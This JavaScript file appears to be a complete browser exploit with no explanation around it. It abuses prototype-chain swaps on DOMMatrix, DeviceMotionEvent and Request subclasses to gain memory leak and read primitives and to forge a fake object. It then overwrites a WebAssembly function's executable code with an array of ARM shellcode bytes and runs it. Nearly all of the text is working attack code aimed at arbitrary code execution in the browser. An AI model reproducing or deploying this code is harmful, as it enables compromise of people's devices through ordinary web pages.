(function(){
  var wasmCode = new Uint8Array([0,97,115,109,1,0,0,0,1,5,1,96,0,1,127,3,2,1,0,7,5,1,1,102,0,0,10,6,1,4,0,65,42,11]);
  var wasmModule = new WebAssembly.Module(wasmCode);
  var wasmInstance = new WebAssembly.Instance(wasmModule, {});
  var wasmFunc = wasmInstance.exports.f;
  var loopCount = 0x10;
  var view = new ArrayBuffer(24);
  var dblArr = new Float64Array(view);
  var intView = new Int32Array(view);
  var bigUintView = new BigUint64Array(view);
  function ftoi(f){ dblArr[0]=f; return bigUintView[0]; }
  function itof(i){ bigUintView[0]=BigInt(i); return dblArr[0]; }
  function i32tof(lo,hi){ intView[0]=lo; intView[1]=hi; return dblArr[0]; }
  var matrixInput=[11,12,13,14,21,22,23,24,31,32,33,34,41,42,43,44];
  var domMatrixImg=new DOMMatrix(matrixInput);
  var height=4, width=3;
  class SubImg extends ImageData {
    constructor(imgData){ super(imgData, height, width); }
    getM13(){ return super.m13; }
  }
  var store=new ArrayBuffer(256);
  var imgData=new Uint8ClampedArray(store, 1, 48);
  var img=new SubImg(imgData);
  var arr=[1.23456789, 2.3456789];
  var objArr=new Array(3); objArr[0]=imgData; objArr[1]=imgData; objArr[2]=imgData;
  function leakImg(i){
    domMatrixImg['a'+i]=1;
    if(i<loopCount){ SubImg.prototype.__proto__={}; } else { SubImg.prototype.__proto__=domMatrixImg; }
    domMatrixImg.m13;
    return img.getM13();
  }
  for(let i=0;i<loopCount;i++){ try{ leakImg(i); }catch(e){} }
  var v13=ftoi(leakImg(loopCount));
  var data_u8=Number(v13>>32n);
  var motionEvent=new DeviceMotionEvent({});
  class SubMatrix extends DOMMatrix {
    constructor(input){ super(input); }
    readContent(){ return super.interval; }
  }
  function readFrom(i, subMatrix){
    motionEvent['a'+i]=1;
    if(i<loopCount){ SubMatrix.prototype.__proto__={}; } else { SubMatrix.prototype.__proto__=motionEvent; }
    motionEvent.interval;
    return subMatrix.readContent();
  }
  var sm0=new SubMatrix(new Array(16).fill(itof(data_u8-0x10)));
  for(let i=0;i<loopCount;i++){ try{ readFrom(i,sm0); }catch(e){} }
  function read64(addr){
    let sm=new SubMatrix(new Array(16).fill(itof(addr-0x10)));
    return ftoi(readFrom(loopCount,sm));
  }
  var handle=Number(read64(data_u8+4)&0xffffffffn);
  var tagged=Number(read64(handle)&0xffffffffn);
  var obj=tagged-1;
  var raw_base=Number(read64(data_u8+8)&0xffffffffn);
  var backing=raw_base-1;
  var targetDouble=ftoi(1.23456789);
  var words=[];
  for(let d=0x100; d<0x180; d+=4){ words.push(read64(obj+d)); }
  var doubleAddr=0, taggedRun=0;
  for(let i=0;i<words.length;i++){ if(words[i]===targetDouble) doubleAddr=obj+0x100+i*4; }
  for(let i=0;i<words.length;i++){
    let v=words[i]; let lo=Number(v&0xffffffffn), hi=Number(v>>32n);
    if(lo===tagged && hi===tagged){ let v2=words[i+1]; if(v2 && Number(v2&0xffffffffn)===tagged){ taggedRun=obj+0x100+i*4; break; } }
  }
  var fdaTagged=doubleAddr-7;
  var faTagged=taggedRun-7;
  var arrElemsField=0, objArrElemsField=0;
  for(let i=0;i<words.length;i++){
    let v=words[i]; let lo=Number(v&0xffffffffn), hi=Number(v>>32n);
    if(lo===fdaTagged && arrElemsField===0) arrElemsField=obj+0x100+i*4;
    if(hi===fdaTagged && arrElemsField===0) arrElemsField=obj+0x100+i*4+4;
    if(lo===faTagged && objArrElemsField===0) objArrElemsField=obj+0x100+i*4;
    if(hi===faTagged && objArrElemsField===0) objArrElemsField=obj+0x100+i*4+4;
  }
  var vtable=Number(read64(data_u8)&0xffffffffn);
  var map=Number(read64(obj)&0xffffffffn);
  var props=Number(read64(obj+4)&0xffffffffn);
  var elems=Number(read64(obj+8)&0xffffffffn);
  var buffer=Number(read64(obj+12)&0xffffffffn);
  var dv=new DataView(store);
  var f=0;
  dv.setUint32(f+0, map, true);
  dv.setUint32(f+4, props, true);
  dv.setUint32(f+8, elems, true);
  dv.setUint32(f+12, buffer, true);
  dv.setUint32(f+16, 0, true);
  dv.setUint32(f+20, 0x1000, true);
  dv.setUint32(f+24, 0x1000, true);
  dv.setUint32(f+28, obj, true);
  dv.setUint32(f+32, 0, true);
  dv.setUint32(0x3c, vtable, true);
  dv.setUint32(0x40, backing+0x44, true);
  dv.setUint32(0x44, backing+1, true);
  class SubMatrix2 extends DOMMatrix {
    constructor(input){ super(input); }
    getFakeObj(){ return super.signal; }
  }
  var req = new Request({});
  var m = new Array(16).fill(0);
  m[2] = i32tof(0, backing+0x3c);
  var sm = new SubMatrix2(m);
  function createFakeObj(i, subMatrix){
    req['a'+i]=1;
    if(i<loopCount){ SubMatrix2.prototype.__proto__={}; } else { SubMatrix2.prototype.__proto__=req; }
    req.signal;
    return subMatrix.getFakeObj();
  }
  for(let i=0;i<loopCount;i++){ try{ createFakeObj(i,sm); }catch(e){} }
  var fake = createFakeObj(loopCount,sm);
  dv.setUint32(28, arrElemsField, true);
  fake[0]=faTagged&0xff; fake[1]=(faTagged>>8)&0xff; fake[2]=(faTagged>>16)&0xff; fake[3]=(faTagged>>24)&0xff;
  objArr[0]=wasmFunc;
  var v=ftoi(arr[0]);
  var funcTagged=Number(v&0xffffffffn);
  var funcObj=funcTagged-1;
  var sharedTagged=Number(read64(funcObj+12)&0xffffffffn);
  var sharedObj=sharedTagged-1;
  var fdTagged=Number(read64(sharedObj+4)&0xffffffffn);
  var fdObj=fdTagged-1;
  var instTagged=Number(read64(fdObj+16)&0xffffffffn);
  var instObj=instTagged-1;
  var jump=Number(read64(instObj+0x40)&0xffffffffn);
  var shell=[240,79,45,233,0,0,160,227,0,16,4,227,3,32,160,227,34,48,160,227,0,64,224,227,0,80,160,227,48,0,45,233,192,112,160,227,0,0,0,239,8,208,141,226,0,176,160,225,0,32,160,227,16,48,160,227,2,32,139,231,4,32,130,226,1,48,83,226,251,255,255,26,12,176,139,229,1,32,160,227,32,33,139,229,0,32,160,227,36,33,139,229,0,32,160,227,64,33,139,229,80,35,12,227,3,32,64,227,68,33,139,229,0,32,160,227,80,33,139,229,80,35,12,227,0,32,64,227,84,33,139,229,1,32,160,227,52,32,139,229,0,0,160,227,0,16,0,227,2,16,64,227,3,32,160,227,34,48,160,227,0,64,224,227,0,80,160,227,48,0,45,233,192,112,160,227,0,0,0,239,8,208,141,226,0,160,160,225,0,96,0,227,2,96,64,227,6,96,138,224,0,15,0,227,61,0,64,227,6,16,160,225,0,32,160,227,0,48,160,227,0,64,160,227,120,112,160,227,0,0,0,239,16,0,139,229,0,0,80,227,34,0,0,10,2,32,160,227,52,32,139,229,5,13,139,226,0,16,160,227,162,112,160,227,0,0,0,239,3,32,160,227,52,32,139,229,0,0,139,226,13,16,160,227,0,32,160,227,1,48,160,227,4,64,139,226,0,80,160,227,240,112,160,227,0,0,0,239,24,0,139,229,4,32,160,227,52,32,139,229,0,64,160,227,40,80,155,229,100,0,85,227,6,0,0,10,21,14,139,226,0,16,160,227,162,112,160,227,0,0,0,239,1,64,132,226,60,0,84,227,245,255,255,186,44,64,139,229,1,32,160,227,48,32,139,229,11,0,160,225,29,0,0,234,5,32,160,227,52,32,139,229,239,142,11,227,173,142,77,227,32,128,139,229,0,0,139,226,9,16,160,227,0,32,160,227,18,62,139,226,4,64,139,226,0,80,160,227,240,112,160,227,0,0,0,239,28,0,139,229,4,0,139,226,7,16,160,227,0,32,160,227,0,48,160,227,0,64,160,227,0,80,160,227,240,112,160,227,0,0,0,239,36,0,139,229,100,128,160,227,40,128,139,229,6,128,160,227,52,128,139,229,0,0,160,227,1,112,160,227,0,0,0,239,240,143,189,232];
  var before=read64(jump);
  dv.setUint32(28, jump, true);
  for(let i=0;i<shell.length;i++){ fake[i]=shell[i]; }
  var after=read64(jump);
  var ret=wasmFunc();
  var base=ret>>>0; var d=[];
  try{ for(var o=0x0c;o<=0x34;o+=4){ var v=Number(read64(base+o)&0xffffffffn); if(v>0x80000000)v-=0x100000000; d.push(o.toString(16)+'='+v); } }catch(e){ d.push('err'); }
  return 'base=0x'+base.toString(16)+' '+d.join(' ');
})()